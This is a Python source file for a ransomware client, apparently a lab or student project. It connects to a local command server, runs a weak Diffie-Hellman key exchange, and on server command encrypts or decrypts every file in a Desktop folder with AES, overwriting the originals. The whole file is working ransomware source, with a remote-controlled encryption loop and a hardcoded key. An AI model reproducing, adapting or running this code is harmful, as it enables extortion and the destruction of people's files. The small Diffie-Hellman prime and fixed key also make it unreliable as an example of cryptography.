import base64
from Crypto.Cipher import AES
from Crypto import Random
import os
import socket
import threading
import hashlib
from diffieHellman import DiffieHellman


client_socket=""

def create_client():
    """
    Create a TCP client socket and connect to the server.
    """
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect(("127.0.0.1", 7766))
    return s

def connect_to_server():
    """
    Connect the client to the server and update UI accordingly.
    """
    global client_socket
    try:
        client_socket = create_client()
    
    except Exception as e:
        pass



def pad(data: bytes, block_size: int = 16) -> bytes:
    pad_len = block_size - (len(data) % block_size)
    if pad_len == 0: pad_len = block_size
    return data + bytes([pad_len]) * pad_len

def unpad(padded: bytes, block_size: int = 16) -> bytes:
    pad_len = padded[-1]
    if pad_len < 1 or pad_len > block_size:
        raise ValueError("bad padding")
    if padded[-pad_len:] != bytes([pad_len]) * pad_len:
        raise ValueError("bad padding")
    return padded[:-pad_len]

class AESCipher:
    def __init__(self, secret_key):
        self.key = secret_key

    def encrypt(self, plaintext):
        plaintext = pad(plaintext, AES.block_size)
        iv = Random.new().read(AES.block_size)
        encryptor = AES.new( self.key, AES.MODE_CBC, iv )
        encrypted_text = encryptor.encrypt( plaintext )
        return base64.b64encode( iv +  encrypted_text)

    def decrypt(self, cipher):
        encrypted_text = base64.b64decode(cipher)
        iv = encrypted_text[:AES.block_size]
        encrypted_text = encrypted_text[AES.block_size:]
        encryptor = AES.new(self.key, AES.MODE_CBC, iv )
        plaintext = encryptor.decrypt(encrypted_text)
        plaintext = unpad(plaintext, AES.block_size)
        return plaintext

def _exchange_keys(my_sock):
        """
        exchanges keys with server using Diffie-Hellman
        """
        a=""
        p = 991
        g = 5
        dh = DiffieHellman(p, g)
        my_public = dh.generate_public_key()

        try:
            my_sock.send(f"KEYEX:{my_public}".encode())
            
            data = my_sock.recv(1024)
            if data.startswith(b"KEYEX:"):
                server_public = int(data[6:].decode())
                secret = dh.generate_shared_secret(server_public)
                secret_bytes = hashlib.sha256(str(secret).encode()).digest()
                a = AESCipher(secret_bytes)
                
        except Exception as e:
            pass
        return a



class RansomewareClient():
    def __init__(self, key):
        self.encryptor = AESCipher(key)
        

    def encrypt_file(self, file_path):
        plaintext = self.read_file(file_path)
        encrypted_text = self.encryptor.encrypt(plaintext)
        self.write_file(file_path, encrypted_text)


    def decrypt_file(self, file_path):
        encrypted_text = self.read_file(file_path)
        plaintext = self.encryptor.decrypt(encrypted_text)
        self.write_file(file_path, plaintext)

    def read_file(self, path):
            with open(path, "rb") as file:
                plaintext = file.read()
                return plaintext

    def write_file(self, path, content):
            with open(path, "wb") as encrypted_file:
                encrypted_file.write(content)
    


    def change_key(self, new_key_b64_str):
        key_bytes = base64.b64decode(new_key_b64_str)
        self.encryptor = AESCipher(key_bytes)

        
def listener_thread(ransomware,a):
    """
    Listen for control commands from the server.
    """
    global client_socket
    while True:
        data = None
        try:
            data = client_socket.recv(1024)
            decryptedData = a.decrypt(data)
        except Exception as e:
            break

        if not decryptedData:
            break  

        if b"<<encrypt_file>>" in decryptedData:
            msg = decryptedData.decode()
            full_msg, _ = msg.split("<<END_OF_message>>", 1)
            ransomware.change_key(full_msg[len('<<encrypt_file>>'):])
            encrypt_folder(ransomware)

        elif b"<<decrypt_file>>" in decryptedData:
            msg = decryptedData.decode()
            full_msg, _ = msg.split("<<END_OF_message>>", 1)
            ransomware.change_key(full_msg[len('<<decrypt_file>>'):])
            decrypt_folder(ransomware)

def encrypt_folder(ransomware):
    os.chdir(r"C:\Users\USER\Desktop\encryptTarget")
    for root, dirs, files in os.walk("."):
        for file in files:
            file_path = os.path.join(root, file)
            ransomware.encrypt_file(file_path)

def decrypt_folder(ransomware):
    os.chdir(r"C:\Users\USER\Desktop\encryptTarget")
    for root, dirs, files in os.walk("."):
        for file in files:
            file_path = os.path.join(root, file)
            ransomware.decrypt_file(file_path)
        
       


connect_to_server()
a =_exchange_keys(client_socket)
ransomware = RansomewareClient(key=b"summer8200sum123")
listener_thread(ransomware,a)
